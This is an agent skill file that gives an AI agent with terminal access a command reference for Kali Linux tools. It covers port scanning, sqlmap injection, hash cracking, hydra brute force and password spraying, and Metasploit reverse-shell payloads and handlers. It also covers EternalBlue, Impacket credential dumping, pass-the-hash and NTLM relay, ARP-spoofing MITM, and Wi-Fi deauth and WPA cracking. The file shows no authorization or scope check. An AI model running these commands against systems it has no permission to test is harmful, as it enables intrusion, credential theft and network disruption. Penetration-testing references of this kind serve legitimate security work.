---
name: kali-tools
description: "Full Kali Linux toolset reference — install, configure, and operate every major security tool across all categories. Also handles Kali WSL/Docker setup on non-Kali systems."
version: 2.0.0
metadata:
  hermes:
    tags: [kali, linux, tools, nmap, metasploit, burpsuite, sqlmap, hashcat, john, impacket, bloodhound, aircrack, forensics, exploitation]
    category: red-team
    requires_toolsets: [terminal]
---

# Kali Linux Tools Expert

Full knowledge of every major Kali tool — installation, configuration, and expert operation.

## References

- `references/tool-commands.md` — Exact command patterns for 60+ tools
- `references/tool-categories.md` — Kali tool categories and what each covers
- `references/install-guide.md` — Installing Kali tools on Ubuntu/Debian/WSL
- `scripts/install_kali_tools.sh` — Install essential tools on Ubuntu/Debian
- `scripts/check_tools.sh` — Check which tools are installed

## When to Use

Trigger when the user:
- Asks how to use any Kali tool
- Needs to install security tools
- Wants to set up Kali on WSL or Docker
- Asks for a command pattern for nmap, sqlmap, hydra, hashcat, metasploit, etc.
- Needs to know which tool to use for a given task

---

## Environment Detection & Setup

```bash
# Check current OS
cat /etc/os-release

# Check which tools are already installed
bash scripts/check_tools.sh

# If on Ubuntu/Debian (including WSL): install Kali tools
bash scripts/install_kali_tools.sh

# Add Kali rolling repo to Ubuntu/Debian for full Kali toolset
# (approach 1 — kali-rolling repo on Ubuntu)
echo "deb http://http.kali.org/kali kali-rolling main non-free contrib" | sudo tee /etc/apt/sources.list.d/kali.list
wget -q -O - https://archive.kali.org/archive-key.asc | sudo apt-key add -
sudo apt update

# (approach 2 — Kali WSL from Microsoft Store)
# Install "Kali Linux" from Windows Store, then:
# wsl --set-default kali-linux
# kali
# sudo apt update && sudo apt install -y kali-linux-default

# (approach 3 — Kali Docker)
docker pull kalilinux/kali-rolling
docker run -it --network host kalilinux/kali-rolling /bin/bash
# Inside container:
apt update && apt install -y kali-linux-headless
```

---

## Tool Quick Reference by Task

### "I need to scan ports"
```bash
nmap -sCV -T4 -p- target              # full TCP, service detection
nmap -sn 10.0.0.0/24                  # host discovery
nmap --script vuln target             # vulnerability scripts
masscan -p1-65535 target --rate=10000 # ultra-fast (install: apt install masscan)
rustscan -a target --ulimit 5000      # rust-based fast scanner
```

### "I need to enumerate web app"
```bash
ffuf -u https://target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -mc 200,301,401,403
gobuster dir -u https://target -w /usr/share/wordlists/dirb/common.txt
feroxbuster -u https://target -w wordlist.txt -x php,js,html
nikto -h https://target -output nikto.txt
nuclei -u https://target -t cves/ -t exposures/
```

### "I need to test for SQLi"
```bash
sqlmap -u "https://target/page?id=1" --dbs --batch
sqlmap -r request.txt --level=5 --risk=3 --dbs --batch   # from Burp saved request
sqlmap -u "https://target/api" --data='{"id":"1"}' --dbms=mysql --dbs
```

### "I need to crack hashes"
```bash
hashcat -m 0 hashes.txt rockyou.txt                      # MD5
hashcat -m 1000 hashes.txt rockyou.txt                   # NTLM
hashcat -m 13100 spn-hashes.txt rockyou.txt --force      # Kerberoast TGS
hashcat -m 18200 asrep-hashes.txt rockyou.txt            # AS-REP
hashcat -m 1800 shadow-hashes.txt rockyou.txt            # sha512crypt (linux)
john --format=NT hashes.txt --wordlist=rockyou.txt       # NTLM with john
john --rules --wordlist=rockyou.txt hashes.txt           # with rules
```

### "I need to brute force a login"
```bash
# HTTP form
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt target http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid credentials" -t 30

# SSH
hydra -L users.txt -P passwords.txt ssh://target -t 4

# SMB
crackmapexec smb target -u users.txt -p passwords.txt --no-bruteforce

# Password spray (check lockout policy first!)
crackmapexec smb target -u users.txt -p 'Password123' --continue-on-success
```

### "I need to run Metasploit"
```bash
msfconsole
# Common flow:
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
run

# Generate payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell.elf

# Search for exploit
search type:exploit platform:windows ms17-010
use exploit/windows/smb/ms17_010_eternalblue
```

### "I need to attack Active Directory"
```bash
# See /pentest-plan references/tool-inventory.md for full AD section

# Impacket suite (covers all AD protocols)
GetUserSPNs.py domain/user:pass -dc-ip DC_IP -request        # Kerberoast
GetNPUsers.py domain/ -no-pass -usersfile users.txt           # AS-REP
secretsdump.py domain/admin:pass@DC_IP                        # dump hashes
psexec.py domain/admin:pass@target                            # shell via SMB
wmiexec.py domain/admin:pass@target                           # shell via WMI
smbexec.py domain/admin@target -hashes :NTLM                 # pass-the-hash
ntlmrelayx.py -tf targets.txt -smb2support                   # NTLM relay
```

### "I need to intercept / MITM traffic"
```bash
# Responder (NBT-NS/LLMNR/mDNS poisoning)
responder -I eth0 -rdwv

# bettercap (ARP + HTTP/S MITM)
bettercap -iface eth0
# bettercap prompt:
net.probe on
net.sniff on
arp.spoof.targets 192.168.1.1
arp.spoof on
https.proxy on

# mitmproxy
mitmproxy --mode transparent -p 8080
mitmproxy --mode socks5 -p 1080
```

### "I need to do wireless testing"
```bash
# Monitor mode
airmon-ng start wlan0
iwconfig wlan0mon

# Capture handshake
airodump-ng wlan0mon
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF wlan0mon   # deauth to force handshake

# Crack WPA2
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap
hashcat -m 22000 capture.hc22000 rockyou.txt             # hcxdumptool modern format

# PMKID attack (no client needed)
hcxdumptool -o capture.pcapng -i wlan0mon --enable_status=1
hcxpcapngtool -o hashes.hc22000 capture.pcapng
hashcat -m 22000 hashes.hc22000 rockyou.txt
```

### "I need to analyze malware / reverse engineer"
```bash
# Static analysis
file binary
strings -a binary | grep -E "http|flag|password|key|cmd"
binwalk binary                         # embedded files
checksec --file=binary                 # security mitigations
readelf -a binary                      # ELF headers
objdump -d binary | head -100          # disassembly

# Ghidra (GUI decompiler)
ghidra &
# File → New Project → Import File → Analysis → Auto-analyze

# radare2
r2 -A binary
# r2 prompt: pdf @ main (disassemble main), afl (list functions), s main (seek)

# Dynamic analysis
ltrace ./binary                        # library calls
strace ./binary                        # syscalls
gdb -q binary
# gdb: run, break main, info registers, x/20x $esp

# Python exploit dev
python3 -c "from pwn import *; ..."
```

### "I need to do forensics"
```bash
# Disk image
dd if=/dev/sda of=disk.img bs=4M status=progress
fdisk -l disk.img
mount -o loop,offset=$((512*2048)) disk.img /mnt/image

# Memory analysis (Volatility 3)
python3 vol.py -f memory.dmp windows.pslist
python3 vol.py -f memory.dmp windows.netscan
python3 vol.py -f memory.dmp windows.cmdline
python3 vol.py -f memory.dmp windows.dumpfiles --pid 1234

# Network capture analysis
tcpdump -r capture.pcap -A | grep -i "password\|pass\|login"
tshark -r capture.pcap -T fields -e http.request.uri -e http.authorization

# File recovery
autopsy &        # GUI forensics suite
photorec disk.img  # file carving
```

---

## Install Kali Metapackages

```bash
# Default tools (most common)
sudo apt install -y kali-linux-default

# Headless (no GUI, for servers/WSL)
sudo apt install -y kali-linux-headless

# Top 10 tools
sudo apt install -y kali-tools-top10

# By category
sudo apt install -y kali-tools-web          # web app testing
sudo apt install -y kali-tools-passwords    # password attacks
sudo apt install -y kali-tools-wireless     # wireless
sudo apt install -y kali-tools-exploitation # exploitation
sudo apt install -y kali-tools-forensics    # forensics
sudo apt install -y kali-tools-post-exploitation  # post-exploitation
sudo apt install -y kali-tools-information-gathering  # recon
sudo apt install -y kali-tools-reverse-engineering    # RE

# Everything
sudo apt install -y kali-linux-everything   # WARNING: ~15GB
```

## Pitfalls

- **WSL networking**: some tools need `--network host` or bridged adapter for raw socket / monitor mode support — WSL2 has limitations for wireless tools
- **Permission errors**: many tools need root; prefix with `sudo` or run as root in containers
- **Monitor mode in WSL**: aircrack-ng and wireless tools generally don't work in WSL without USB passthrough (usbipd-win)
- **Responder conflicts**: only one service can listen on 445/135/etc — disable Samba first
- **Rate limits**: always use `-T3` or `-T4`, never `-T5` on shared/prod environments
